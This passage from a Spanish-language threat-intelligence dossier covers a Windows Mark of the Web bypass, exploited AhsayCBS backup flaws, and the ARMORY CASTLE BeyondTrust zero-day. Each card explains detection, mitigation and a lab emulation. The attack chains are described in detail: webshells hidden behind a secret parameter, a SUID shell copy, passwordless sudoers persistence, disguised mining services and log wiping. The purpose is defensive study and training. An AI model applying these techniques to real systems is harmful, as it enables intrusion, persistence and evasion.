              <p>Windows marca todo fichero descargado de internet, correo o mensajería con un atributo oculto llamado <strong>Mark of the Web</strong> (MOTW), que activa comprobaciones adicionales al abrirlo — SmartScreen, la Vista protegida de Office, el bloqueo de macros, Smart App Control y el aviso del Administrador de datos adjuntos. CVE-2026-96951 es un fallo de inyección de comandos en el propio Windows Shell que permite construir un fichero capaz de despojarse de esa marca antes de que el sistema la evalúe, de forma que al abrirse se trata como si el usuario lo hubiera creado en local y ninguno de esos controles se activa. El vector de entrega exacto no lo ha hecho público Microsoft, pero el propio CVSS (AV:N/AC:L/PR:N/UI:R) ya dice lo esencial — explotable por red, sin privilegios previos, pero exige que la víctima abra o interactúe con el fichero; el atacante no puede forzar la ejecución automática. La población expuesta es, según los analistas de Patch Tuesday, prácticamente todo el parque de Windows 10/11 y Windows Server en soporte.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Microsoft confirmó explotación activa en el aviso del 13 de octubre de 2026, pero no ha publicado qué actor, campaña o malware concreto lo está usando — a diferencia de un bypass de MOTW distinto y ya cerrado en 2022, que QBot y Magniber explotaron documentadamente con JS firmados de forma malformada, de este no hay todavía atribución pública ni muestra conocida. CISA lo añadió a su catálogo <strong>KEV</strong> el mismo 13 de octubre, con plazo de remediación para agencias federales de EEUU el 16 de octubre. El fallo fue reportado por Riku Bamba y Yuya Chudo (Fujitsu), por Benoit Sevens usando Claude de Anthropic como herramienta de análisis, y por un investigador identificado solo como yhw.</p>
              <p>Nota de alcance. A fecha de esta revisión no se ha publicado ninguna campaña, actor ni víctima concretos asociados a este CVE, solo la confirmación de explotación de Microsoft y su entrada en KEV, así que la ficha encaja mejor en el Libro de CVEs que en este dossier y se mantiene aquí hasta que aparezca una campaña documentada.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza, buscar ficheros que se ejecutan o abren sin que conste el flujo alternativo de zona de Internet en su registro NTFS, cuando el propio historial de descarga del navegador o del cliente de correo sí muestra que el fichero llegó de fuera — esa discrepancia es la huella del bypass, no un hash o dominio concreto. Fuentes de datos, telemetría EDR de creación de procesos correlacionada con el origen del fichero (adjunto, descarga de navegador, mensajería), Sysmon Event ID 15 para la creación de flujos alternativos de datos y Event ID 1/11 para procesos hijo inesperados lanzados por Explorer o por aplicaciones de ofimática justo tras abrir un fichero reciente. Ningún proveedor ha publicado IOCs de red o de fichero para esta campaña en concreto — Microsoft y CISA solo confirman el CVE, así que la caza tiene que apoyarse en el patrón de comportamiento.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Aplicar el parche de octubre de 2026 con prioridad sobre el resto del lote de ese mes, por ser el único de los tres zero-days con explotación confirmada y por afectar a prácticamente todo el parque Windows. No tratar MOTW como control único — reglas de reducción de superficie de ataque (ASR) y application control que no dependan de esa marca, filtrado de adjuntos en la pasarela de correo, y restricciones de ejecución de scripts y ejecutables desde carpetas de descarga o temporales escribibles por el usuario.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> servir desde K un fichero a W y ver cómo Windows le pone el Mark of the Web, qué controles dispara y qué contenedores conservan la marca, y cazar después en Sysmon la creación del flujo</p><p><strong>Qué hace el atacante.</strong> Windows marca lo descargado con un flujo oculto que activa SmartScreen, la Vista protegida y el bloqueo de macros. El atacante prepara un fichero que, al abrirse, hace que Windows no aplique esa marca o la pierda, así lo malicioso se abre sin avisos. Deja un fichero llegado de fuera que se ejecuta sin flujo de zona y procesos hijo de Explorer o de Office justo después</p><div class="lb-meta"><span class="lb-base">Laboratorio K y W</span><span>30 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En K levanta un servidor web sencillo en labnet con un fichero de texto inofensivo, un ZIP y una ISO que lo contengan.</span></li><li><span>Desde W descarga los tres desde K con el navegador.</span></li><li><span>Mira con PowerShell el flujo <code>Zone.Identifier</code> de cada descarga y anota la zona y la URL de origen.</span></li><li><span>Extrae el ZIP y monta la ISO y comprueba qué ficheros conservan la marca y cuáles no.</span></li><li><span>Busca en Sysmon el Event ID 15 de creación del flujo y comprueba que tu W tiene el parche del CVE del aviso.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> el flujo <code>Zone.Identifier</code> con ZoneId 3 y la URL de K en el fichero descargado, Sysmon 15 con su creación, y qué contenedores propagan la marca y cuáles no.</p><p><strong>Cómo limpiar.</strong> borra los ficheros descargados y para el servidor web de K.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> la documentación de Microsoft sobre Mark of the Web.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.bleepingcomputer.com/news/microsoft/microsoft-october-2026-patch-tuesday-fixes-1-411-flaws-3-zero-days/" target="_blank" rel="noopener">BleepingComputer — Microsoft October 2026 Patch Tuesday fixes 1,411 flaws, 3 zero-days</a></li>
                <li><a href="https://www.securityweek.com/microsoft-patches-record-1413-vulnerabilities-including-exploited-windows-zero-day/" target="_blank" rel="noopener">SecurityWeek — Microsoft Patches Record 1,413 Vulnerabilities, Including Exploited Windows Zero-Day</a></li>
                <li><a href="https://socprime.com/blog/cve-2026-96951-analysis/" target="_blank" rel="noopener">SOC Prime — CVE-2026-96951 Analysis</a></li>
                <li><a href="https://www.crowdstrike.com/en-us/blog/patch-tuesday-analysis-october-2026/" target="_blank" rel="noopener">CrowdStrike — Patch Tuesday Analysis, October 2026</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-ahsaycbs" data-cat="supply" data-added="2026-10-15" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">AhsayCBS — bypass de autenticación y RCE encadenados para webshells y minería</p>
              <p class="case-summary">Dos fallos encadenados en la consola de backup que usan proveedores de servicios gestionados dan ejecución como SYSTEM, ya explotados para plantar webshells y minar criptomoneda.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Cadena de suministro</span>
                <span class="tag tag-attck">T1190</span>
                <span class="tag tag-attck">T1505.003</span>
                <span class="tag tag-attck">T1543.003</span>
                <span class="tag tag-attck">T1496.001</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>AhsayCBS es la consola de administración del software de backup Ahsay, usada sobre todo por proveedores de servicios gestionados (MSP) e integradores de sistemas para operar las copias de seguridad de sus clientes. Huntress documentó explotación activa, entre el 7 y el 12 de octubre de 2026, de dos vulnerabilidades encadenadas contra instancias expuestas a internet, <code>CVE-2026-105133</code> y <code>CVE-2026-105134</code>. CISA las añadió a su catálogo KEV el 14 de octubre junto con otros dos CVEs explotados en productos de Palo Alto y Cisco, con plazo de remediación para agencias federales de EEUU el 17 de octubre.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p><code>CVE-2026-105133</code>, de severidad media, es un fallo de autenticación insuficiente en el método <code>checkSysPwd</code> del API de AhsayCBS. <code>CVE-2026-105134</code>, crítico, es un bypass de autenticación en el endpoint de replicación <code>/rps/api/json/UpdateReceivers.do</code> que acepta un token arbitrario en lugar de una credencial válida y entrega ejecución de código como NT AUTHORITY\SYSTEM. Encadenados, el atacante bypassea primero la autenticación y configura después un receptor de replicación malicioso que deja caer un webshell JSP en el directorio que sirve la propia aplicación. Desde ahí, varios incidentes muestran la misma cadena de post-explotación, descarga con <code>certutil</code> y <code>curl</code> de un script de PowerShell (<code>Taskgmr.ps1</code>), un binario NSSM renombrado <code>msedge.exe</code> que instala un servicio persistente disfrazado de actualizador de Edge (<code>MicrosoftEdgeUpdateSvc</code>), y el minero XMRig renombrado <code>edge.exe</code> apuntando a un pool externo por el puerto 8029. En al menos un incidente, el atacante bajó además <code>WinRing0x64.sys</code>, un driver de kernel legítimo pero con vulnerabilidad conocida que da acceso de bajo nivel al hardware, la técnica BYOVD. El propio script de PowerShell comprueba si el Administrador de tareas está abierto y, si lo está, detiene el servicio del minero para no ser visto, reactivándolo al cerrarse esa ventana.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Huntress detectó la primera explotación el 7 de octubre a las 23:20 UTC y confirmó cinco organizaciones afectadas en los primeros días, además de comprobar que la rama 10.3.4 también era vulnerable pese a reportes iniciales que la daban por segura. Ahsay había publicado parches previos (v9.15.2.59 y v10.3.4.0) que no corrigieron del todo ninguno de los dos fallos, y solo con los hotfixes del 12 de octubre (10.3.4.45 para v10, 9.15.2.70 para v7-v9) Huntress confirmó cerrado el punto de entrada inicial.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza, buscar procesos hijo inesperados lanzados desde <code>cbssvcX64.exe</code> o <code>cbssvcX86.exe</code>, el ejecutable del servicio AhsayCBS, que en operación normal no debería generar hijos fuera de tareas de mantenimiento conocidas. Fuentes de datos, telemetría EDR de creación de procesos y de servicios nuevos, logs de PowerShell con bloques de script que combinan comprobación del Administrador de tareas con arranque o parada de un servicio, y ejecución de <code>certutil</code> o <code>curl</code> lanzada desde el proceso del servicio de backup. Huntress publicó IOCs completos (dominios de descarga sobre un bucket de Alibaba Cloud OSS, hashes SHA256 del miner y del binario NSSM, IPs de infraestructura) y cuatro reglas Sigma en su repositorio de threat intel, entre ellas detección del binario NSSM disfrazado de Edge con el flag <code>--daemonized</code> y de la descarga por línea de comandos de WinRing0.</p>
              <p>Búsquedas concretas en Windows, Event ID 7045 con un servicio llamado <code>MicrosoftEdgeUpdateSvc</code> cuya ruta no está bajo <code>Program Files</code> (los servicios reales del actualizador de Edge se llaman <code>edgeupdate</code> y <code>edgeupdatem</code>), Sysmon Event ID 6 por la carga de <code>WinRing0x64.sys</code>, Sysmon Event ID 3 hacia el puerto 8029 y Sysmon Event ID 1 con <code>certutil</code> o <code>curl</code> cuyo padre es <code>cbssvcX64.exe</code>.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Aplicar el hotfix correspondiente (10.3.4.45 o 9.15.2.70) sin esperar al próximo ciclo de parcheo, dado que versiones previas de ambas ramas quedaron vulnerables pese a parches anteriores. Restringir el acceso a la consola AhsayCBS a IPs de confianza o VPN en vez de exponerla directamente a internet. Si se confirma compromiso, reconstruir desde una imagen limpia en vez de solo retirar el malware visible, Huntress advierte de posibles puertas traseras secundarias no detectadas en el primer triage.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> emular desde K contra W la post-explotación que Huntress vio en AhsayCBS, descarga con herramientas nativas, servicio disfrazado de actualizador de Edge y un proceso que imita a un minero, y cazar después en W cada huella</p><p><strong>Qué hace el atacante.</strong> entra por los dos fallos encadenados de la consola, deja un webshell, descarga con <code>certutil</code> y <code>curl</code> un script que instala con NSSM un servicio con nombre de actualizador de Edge y arranca un minero renombrado, que además se detiene si alguien abre el Administrador de tareas. Deja procesos hijo del servicio de backup, un servicio nuevo con ruta rara y CPU alta sostenida</p><div class="lb-meta"><span class="lb-base">Laboratorio K y W</span><span>45 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En W toma una instantánea con Sysmon activo y, en K, levanta un servidor web en labnet con un fichero inofensivo.</span></li><li><span>En W lanza la prueba de <code>Atomic Red Team</code> para T1105 con <code>certutil</code> apuntando al fichero de K.</span></li><li><span>En W crea con <code>NSSM</code> renombrado un servicio de prueba llamado como un actualizador de Edge que solo ejecute un programa inofensivo que consuma CPU.</span></li><li><span>Revisa en el Administrador de tareas y en Sysmon qué proceso consume CPU y quién lo lanzó.</span></li><li><span>Pasa los EVTX por <code>Hayabusa</code> y localiza el Sysmon 1 de <code>certutil</code>, el 7045 del servicio con ruta fuera de <code>Program Files</code> y el Sysmon 3 hacia K.</span></li><li><span>Lee el aviso de Ahsay y el informe de Huntress y apunta qué endpoint estaba afectado y sus reglas Sigma.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en W, un Sysmon 1 de <code>certutil</code> descargando desde K, un 7045 del servicio disfrazado de Edge con su ruta real y un proceso hijo de NSSM con CPU alta, la misma cadena que Huntress describe tras el webshell.</p><p><strong>Cómo limpiar.</strong> borra el servicio de prueba, para el servidor web de K y restaura la instantánea de W.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> los retos de cryptojacking de LetsDefend.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.huntress.com/blog/ahsaycbs-flaws-exploit" target="_blank" rel="noopener">Huntress — AhsayCBS Flaws Exploited to Drop Webshells and XMRig Cryptominer</a></li>
                <li><a href="https://www.bleepingcomputer.com/news/security/unpatched-ahsaycbs-flaws-exploited-to-deploy-webshells-mine-crypto/" target="_blank" rel="noopener">BleepingComputer — Unpatched AhsayCBS flaws exploited to deploy webshells, mine crypto</a></li>
                <li><a href="https://www.helpnetsecurity.com/2026/10/15/cve-2026-0322-cve-2026-76519-cve-2026-105133-cve-2026-105134-exploted/" target="_blank" rel="noopener">Help Net Security — CISA flags exploited flaws in Palo Alto, Cisco and Ahsay products</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-armorycastle" data-cat="apt" data-added="2026-10-16" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">ARMORY CASTLE — zero-day en BeyondTrust Remote Support para espionaje</p>
              <p class="case-summary">Un fallo de subida de ficheros sin autenticar en un appliance de soporte remoto da acceso root persistente que ni el propio parche elimina.</p>
              <div class="case-tags">
                <span class="tag tag-cat">APT / Ciberarma</span>
                <span class="tag tag-attck">T1190</span>
                <span class="tag tag-attck">T1548.003</span>
                <span class="tag tag-attck">T1572</span>
                <span class="tag tag-attck">T1505.003</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>BeyondTrust Remote Support (antes Bomgar) es un appliance de soporte remoto y acceso privilegiado muy usado por mesas de ayuda y proveedores MSP para conectarse a los equipos de sus clientes. Mandiant y Google Threat Intelligence Group documentaron explotación activa, desde finales de agosto de 2026, de un fallo de subida de ficheros sin autenticar registrado como <code>CVE-2026-102764</code>, que afecta a versiones hasta la 26.2.3. GTIG atribuye la actividad al grupo <strong>ARMORY CASTLE</strong>, antes rastreado como UNC5221 y sospechoso de vínculos con China, por la coincidencia de herramientas y TTPs con intrusiones anteriores, sin dar un nivel de confianza explícito para esta intrusión (la confianza baja a moderada que circuló en prensa no aparece en el informe original). BeyondTrust parcheó sus tenants SaaS el 9 de octubre y publicó el aviso y el CVE el 15 de octubre de 2026.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>El fallo de subida arbitraria de ficheros entrega una primera webshell de staging en <code>/app_84304470%2Ephp</code>, que Mandiant no pudo recuperar. Unos 11 minutos después aparece en el directorio web del appliance <code>mangoapi.php</code>, la webshell que la propia Mandiant bautiza <strong>SAWFLY</strong>, que cifra comandos y resultados con RC4 sobre una codificación Base32 propia y devuelve un 404 si la petición no incluye el parámetro <code>_c94mfe</code>, lo que la esconde de cualquier escáner que no conozca ese detalle. Para escalar a root, los atacantes copian el shell del sistema a <code>/usr/bin/dbus-authd</code>, lo marcan como propiedad de root y le activan el bit SUID, dejando una vía de escalada reutilizable sin depender de un segundo exploit. Para persistir, un script de arranque llamado <code>zz-root-persist</code> modifica <code>/ns/config/sudoers.template</code> y concede a la cuenta de servicio sudo sin contraseña, un cambio que sobrevive a reinicios, a restablecer la configuración y al propio parche del CVE. Con credenciales de administrador ya comprometidas, abusan de la utilidad nativa <code>bt-secrets</code> para consultar el vault específico del sitio y la caja fuerte de contraseñas de todo el appliance, y borran los registros de esas consultas. Elevan además los roles Jump Item y Team de una cuenta a Administrador para abrir sesiones de soporte remoto hacia otros sistemas internos y extraer inventarios y documentos. Para salir sin levantar sospechas despliegan <strong>BARECLAW</strong> (ver ficha en Herramientas), un tunneler propio escrito en C que monta un proxy SOCKS5 sobre WebSocket, con autenticación por token y ofuscación XOR del tráfico, escuchando en el puerto 19800 bajo la ruta <code>/uidchanarge</code>, y modifican las reglas de HAProxy del propio appliance para que las peticiones que coinciden con esa ruta se enruten hacia el tunneler en vez de hacia el tráfico legítimo, mezclándose con el proxy inverso que ya existía.</p>
              <p>Detalle del informe original de GTIG. SAWFLY se aloja en <code>/%SITE_SERVICE_ACCOUNT%/ingredi/app/laravel/public/</code> y cifra con RC4 de 256 bits. BARECLAW se ejecuta desde <code>/tmp/ingredi_ws</code> escuchando en <code>127.0.0.1:19800</code>, publicado a través de un backend de HAProxy llamado <code>webskd3</code> en <code>/ns/config/haproxy.conf</code>. El script de persistencia vive en <code>/home/bomgar/sbin/post_boot.d/zz-root-persist</code> y, tras añadir la línea NOPASSWD a la plantilla, regenera la configuración con la utilidad nativa <code>bt-sysconfig</code> (T1548.003), mientras el binario SUID es T1548.001. Las consultas a <code>/ns/sbin/bt-secrets</code> quedan en <code>/home/bomgar/log/bt-secrets.log</code>, que los atacantes borraron junto con <code>/ns/log/auth.log</code>, <code>/ns/log/http-access.log</code> y <code>/var/log/messages</code>.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Google Threat Intelligence Group advierte que, con el fallo ya público, es probable que ARMORY CASTLE pase de una explotación selectiva a un uso oportunista mucho más amplio, el mismo patrón que el grupo mostró antes contra Ivanti Connect Secure (ver ficha UTA0576 en este dossier). Hasta la fecha de publicación no hay atribución de víctimas concretas ni cifra de appliances comprometidos.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza, buscar peticiones POST contra <code>/app_84304470%2Ephp</code> o contra <code>mangoapi.php</code>, en especial con el parámetro <code>_c94mfe</code>, binarios con bit SUID propiedad de root allí donde no debería haberlos, como un <code>dbus-authd</code> que no es el real, cambios no planificados en <code>/ns/config/sudoers.template</code> o en scripts de arranque, reglas de HAProxy que no coinciden con la configuración de gestión conocida, conexiones en el puerto 19800 o hacia la ruta <code>/uidchanarge</code>, y consultas a <code>bt-secrets</code> correlacionadas con cambios de rol Jump Item o Team a Administrador. Como los atacantes borran registros tras acceder al vault, un hueco inexplicado en los logs del propio appliance es en sí mismo una señal a cazar, no solo ausencia de evidencia.</p>
              <p>Del informe de GTIG. Eventos <code>user_changed</code> que suben un rol Jump Item o Team de No Access a Administrator, eventos <code>user_added</code>, <code>api_account</code> o <code>security_provider</code> sin ticket de cambio, <code>/login</code> correctos desde rangos residenciales o de VPN y fuera de horario, peticiones a rutas fuera del conjunto propio de Remote Support (ficheros .php desconocidos y upgrades a WebSocket) y huecos en el reenvío de syslog acotados a una sola sesión, que GTIG considera un indicador fuerte de borrado de logs. Logs a revisar, <code>/ns/log/*</code>, <code>/var/log/messages</code> y <code>httpd_access.log</code> y <code>httpd_error.log</code> bajo <code>/home/%SITE_SERVICE_ACCOUNT%/ingredi/log/</code>. GTIG publica la regla YARA de caza <code>G_Hunting_Webshell_SAWFLY_1</code> (alfabeto Base32, bucle RC4, <code>pack('H*',</code>, <code>@eval(</code> y <code>http_response_code(404)</code> en un PHP de menos de 20 KB), otra para el ELF de BARECLAW y los SHA-256 <code>dc14e215269a93fdbc4c1a80b984c23faf7af0911c6dbb85309796a6f2ae95fb</code> (mangoapi.php) y <code>1f19b9a27d79c11bda00a1e8faf74a7fdd683d38ccef1b60df2fd0307e3aa462</code> (ingredi_ws). Las IPs están redactadas en el informe público y el resto de IOCs va en una colección de GTI en VirusTotal.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Los tenants SaaS ya están parcheados por el proveedor desde el 9 de octubre, los self-hosted en 24.3.1 o posterior deben aplicar BT26-05-RS, y las versiones más antiguas deben actualizar antes de poder parchear. El parche no elimina la persistencia ya plantada, binario SUID y entrada en sudoers sobreviven a la actualización, así que Mandiant recomienda tratar cualquier appliance expuesto a internet como potencialmente comprometido, preservar evidencia forense antes de tocarlo, aislarlo y reconstruirlo desde una imagen limpia y ya parcheada en vez de confiar en un parche in situ.</p>
              <p>GTIG insiste en el orden. Primero preservar (snapshot con memoria y copia del disco, más syslog, logs del proxy inverso o WAF y del firewall de todo el periodo expuesto), después aislar deshabilitando sin borrar sesiones, Jump Clients, Jumpoints y cuentas API, y solo tras parchear o reconstruir rotar credenciales, porque rotarlas antes las entrega a un atacante que aún controla el appliance. Como endurecimiento, SAML SSO con MFA resistente a phishing, rol por defecto No Access para Jump Items, cuentas API con permisos mínimos y credenciales privilegiadas en un vault externo.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> emular desde K contra L la cadena de ARMORY CASTLE, subida de una web shell por un formulario vulnerable, escalada con un binario SUID y persistencia en sudoers, y cazar después en L cada huella con <code>auditd</code>, el log web y una comparación de hashes</p><p><strong>Qué hace el atacante.</strong> aprovecha una subida de ficheros sin autenticar para dejar una web shell de staging y, minutos después, otra más completa que solo responde si recibe un parámetro secreto y devuelve 404 al resto. Desde ella copia el shell del sistema como binario SUID con nombre de servicio legítimo, añade a la plantilla de sudoers una línea sin contraseña para su cuenta de servicio y monta un túnel SOCKS5 sobre WebSocket escondido detrás del proxy inverso. Deja ficheros PHP nuevos, peticiones POST a rutas raras, un SUID fuera de inventario, cambios en sudoers y en HAProxy, y huecos en los logs</p><div class="lb-meta"><span class="lb-base">Laboratorio K y L</span><span>60 min</span><span>6 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En L levanta en Docker una aplicación vulnerable de práctica con subida de ficheros sin restricciones, como <code>DVWA</code>, añade reglas de <code>auditd</code> sobre su directorio web, sobre <code>/etc/sudoers</code> y sobre los cambios de permisos, y guarda una lista de hashes del directorio web y de los binarios SUID.</span></li><li><span>Desde K explota la subida de ficheros de DVWA para dejar una web shell PHP inofensiva de prueba y, unos minutos después, una segunda con otro nombre que solo responda a un parámetro que tú elijas, como hizo el actor con su staging y SAWFLY.</span></li><li><span>Con acceso root al contenedor de prueba, simulando la escalada ya conseguida, copia el shell del sistema a una ruta con nombre de servicio legítimo con bit SUID y añade una línea sin contraseña en sudoers para el usuario del servidor web, usando como guía las pruebas de <code>Atomic Red Team</code> de T1548.001 y T1548.003.</span></li><li><span>Desde K lanza varias peticiones POST a la segunda web shell, con y sin el parámetro secreto, para ver la diferencia entre 200 y 404.</span></li><li><span>En L vuelve a calcular los hashes y la lista de SUID y compárala con la guardada.</span></li><li><span>Revisa el log de acceso del servidor web y los eventos de <code>auditd</code> con <code>ausearch</code> buscando la creación de los PHP, el cambio de permisos con SUID y la escritura en sudoers.</span></li><li><span>Pasa tus web shells por la regla YARA <code>G_Hunting_Webshell_SAWFLY_1</code> del informe de GTIG para ver qué cadenas busca y por qué tu fichero de prueba no las cumple.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> los dos PHP nuevos en la comparación de hashes y POST hacia ellos en el log de acceso, 404 sin el parámetro y 200 con él, un SUID nuevo fuera de inventario y, en <code>auditd</code>, las escrituras sobre el directorio web y sobre sudoers, el mismo rastro que GTIG describe en el appliance.</p><p><strong>Cómo limpiar.</strong> borra las web shells, el binario SUID y la línea de sudoers, quita las reglas de <code>auditd</code> y para los contenedores.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> el informe de GTIG sobre ARMORY CASTLE, que incluye las reglas YARA, y los retos de web shell de LetsDefend.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://cyberpress.org/hackers-exploit-beyondtrust-zero-day/" target="_blank" rel="noopener">Cyber Press — Hackers Exploit BeyondTrust Zero-Day to Establish Persistent Root Access and Target Credentials</a></li>
                <li><a href="https://gbhackers.com/beyondtrust-zero-day-exploited/" target="_blank" rel="noopener">GBHackers — Google Warns Chinese Hackers Exploited Critical BeyondTrust Zero-Day to Gain Root Access</a></li>
                <li><a href="https://cloud.google.com/blog/topics/threat-intelligence/armory-castle-exploits-beyondtrust" target="_blank" rel="noopener">Google Threat Intelligence Group — ARMORY CASTLE exploits BeyondTrust Remote Support (CVE-2026-102764)</a></li>
                <li><a href="https://beyondtrust.com/blog/entry/bt26-05" target="_blank" rel="noopener">BeyondTrust — BT26-05</a></li>
              </ul>
            </div>
          </div>
        </details>
`);
